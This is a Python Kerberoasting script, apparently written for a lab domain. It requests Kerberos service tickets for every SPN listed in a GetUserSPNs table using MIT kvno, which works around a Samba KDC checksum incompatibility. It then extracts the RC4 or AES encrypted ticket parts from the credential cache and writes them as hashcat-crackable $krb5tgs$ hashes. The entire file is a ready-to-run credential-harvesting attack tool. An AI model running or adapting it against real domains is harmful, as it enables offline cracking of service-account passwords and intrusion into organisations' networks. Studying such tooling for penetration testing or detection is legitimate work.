#!/usr/bin/env python3
"""Request TGS tickets with MIT Kerberos and turn them into hashcat hashes.

Impacket's TGS-REQ authenticator uses a checksum type that Samba's Heimdal KDC
rejects (KRB_AP_ERR_INAPP_CKSUM). MIT's `kvno` talks to the same KDC happily,
so we use it for the ticket request and then convert the resulting ccache
entries into the same format Impacket's GetUserSPNs -request would emit.

Usage: ccache_to_hashcat.py SPNS_TABLE OUTPUT_FILE
"""

import os
import re
import subprocess
import sys
from binascii import hexlify

from impacket.krb5.asn1 import Ticket
from impacket.krb5.ccache import CCache
from pyasn1.codec.der.decoder import decode as der_decode

RC4 = 23
AES128 = 17
AES256 = 18

SPN_RE = re.compile(r"^[A-Za-z0-9][\w.\-]*/[^\s]+")


def parse_spns(path):
    """Read GetUserSPNs' table and return an ordered {SPN: account} mapping."""
    pairs = {}
    with open(path, errors="replace") as fh:
        for line in fh:
            parts = line.split()
            if len(parts) < 2:
                continue
            spn, account = parts[0], parts[1]
            if not SPN_RE.match(spn):
                continue
            pairs[spn] = account
    return pairs


def request_tickets(pairs, domain):
    for spn in pairs:
        principal = "%s@%s" % (spn, domain)
        print("[+] requesting TGS for %s" % principal)
        subprocess.run(["kvno", principal], check=True,
                       stdout=subprocess.DEVNULL)


def convert(ccache_path, pairs, domain, out_path):
    ccache = CCache.loadFile(ccache_path)
    if ccache is None:
        raise SystemExit("Could not load ccache from %s" % ccache_path)

    hashes = []
    for spn, account in pairs.items():
        cred = ccache.getCredential("%s@%s" % (spn, domain))
        if cred is None:
            cred = ccache.getCredential(spn)
        if cred is None:
            print("[-] no ccache credential for %s" % spn, file=sys.stderr)
            continue

        ticket, _ = der_decode(cred.ticket["data"], asn1Spec=Ticket())
        realm = str(ticket["realm"])
        etype = int(ticket["enc-part"]["etype"])
        cipher = ticket["enc-part"]["cipher"].asOctets()
        spn_label = spn.replace(":", "~")

        if etype == RC4:
            # RFC 4757: first 16 bytes are the checksum.
            checksum, data = cipher[:16], cipher[16:]
            entry = "$krb5tgs$%d$*%s$%s$%s*$%s$%s" % (
                etype, account, realm, spn_label,
                hexlify(checksum).decode(), hexlify(data).decode())
        elif etype in (AES128, AES256):
            # AES CTS-HMAC-SHA1-96: last 12 bytes are the checksum.
            checksum, data = cipher[-12:], cipher[:-12]
            entry = "$krb5tgs$%d$%s$%s$*%s*$%s$%s" % (
                etype, account, realm, spn_label,
                hexlify(checksum).decode(), hexlify(data).decode())
        else:
            print("[-] skipping %s: unsupported etype %d" % (spn, etype),
                  file=sys.stderr)
            continue

        print("[+] got ticket for %s (etype %d, account %s)" %
              (spn, etype, account))
        hashes.append(entry)

    if not hashes:
        raise SystemExit("No usable TGS tickets were converted")
    with open(out_path, "w") as fh:
        fh.write("\n".join(hashes) + "\n")
    print("[+] wrote %d hash(es) to %s" % (len(hashes), out_path))


def main():
    spns_path = sys.argv[1] if len(sys.argv) > 1 else "/work/out/spns.txt"
    out_path = sys.argv[2] if len(sys.argv) > 2 else "/work/out/kerberoast.txt"
    domain = os.getenv("DOMAIN", "LAB.LOCAL")
    ccache = os.getenv("KRB5CCNAME", "/tmp/krb5cc_0").replace("FILE:", "")

    pairs = parse_spns(spns_path)
    if not pairs:
        raise SystemExit("No SPNs found in %s" % spns_path)
    request_tickets(pairs, domain)
    convert(ccache, pairs, domain, out_path)


if __name__ == "__main__":
    main()
